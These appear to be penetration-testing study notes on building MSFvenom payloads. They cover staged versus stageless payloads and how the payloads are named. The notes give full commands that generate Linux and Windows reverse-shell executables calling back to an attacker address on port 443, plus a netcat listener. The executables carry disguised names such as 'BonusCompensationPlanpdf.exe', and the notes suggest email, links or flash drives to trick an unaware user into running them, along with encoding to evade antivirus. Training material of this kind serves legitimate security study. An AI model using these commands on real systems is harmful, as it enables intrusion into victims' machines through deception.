- To `run the exploit module`, `deliver the payload`, and `establish the shell session`, we needed to communicate with the system in the first place.
- One such way may be to use `MSFvenom` to craft a payload and send it via email message or other means of social engineering to drive that user to execute the file.
- In addition to providing a payload with flexible delivery options, MSFvenom also allows us to `encrypt` & `encode` payloads to bypass common anti-virus detection signatures.

### Practicing with MSFvenom

`msfvenom -l payloads`
#### Staged vs Stageless Payloads

- `Staged` payloads are payloads that send a partial component of the payload called a `stage` which initiates a connection from the target with the attacker to download the balance payload 
- `Stageless Payload` are payloads that do not have a stage. The entire payload will be sent in a single go without any stage.
- Stageless payloads are beneficial in an environment with low internet bandwidth and latency issues. Staged payloads can be unstable in these environments.
- `Stageless Payloads` can also sometimes be better for evasion purposes due to less traffic passing over the network to execute the payload.

**Note**: This concept is further well explained by Rapid 7 in this blog post on [stageless Meterpreter payloads](https://www.rapid7.com/blog/post/2015/03/25/stageless-meterpreter-payloads/).


##### MSFvenom - Naming Convention

1. The `name` give s  the `first marker`.
2. In a **Staged Payload** `linux/x86/shell/reverse_tcp` is a staged payload.
3. We can tell from the name since each / in its name represents a stage from the shell forward. So `/shell/` is a stage to send and `/reverse_tcp` is another.
4. In a **Stageless Payload** its all pressed together `linux/zarch/meterpreter_reverse_tcp`. 
5. Eg: **Staged**: `windows/meterpreter/reverse_tcp` & **Stageless**: `windows/meterpreter_reverse_tcp`
6. So the essential difference is `/` or `_`. 

---
### Buiding a Stageless Payload

#### Building 
`msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f elf > createbackup.elf`

##### Explanation

1. `msfvenom` - Calls msfvenom
2. `-p` - This options indicates to msfvenom to create a payload
3. `linux/x64/shell_reverse_tcp` - Specifies a `Linux` `64-bit` stageless payload that will initiate a TCP-based reverse shell (`shell_reverse_tcp`).
4. `LHOST=10.10.14.113 LPORT=443` - When executed, the payload will call back to the specified IP address (`10.10.14.113`) on the specified port (`443`).
5. `-f elf` - The `-f` flag specifies the format the generated binary will be in. In this case, it will be an [.elf file](https://en.wikipedia.org/wiki/Executable_and_Linkable_Format).
6. `>createbackup.elf` - Creates the .elf binary and names the file createbackup.
---
### Executing a Stageless Payload

1. Post creation of the payload we need to get it onto the target system. Some common ways of doing this are:- 

	-  Email message with the file attached.
	- Download link on a website.
	- Combined with a Metasploit exploit module (this would likely require us to already be on the internal network).
	- Via flash drive as part of an onsite penetration test.

2. Post delivering the payload we expect an unaware user to click the file in the email.
3. **NC Connection**: We would have the listener ready on our attack box to catch the connection `sudo nc -lvnp 443`.
#### Building a simple Stageless Payload for Windows

`msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f exe > BonusCompensationPlanpdf.exe`

![[winpayload.png]]

Now all the user has to do is click on the payload and if the AV was disabled the file would be executed and we would have a shell session.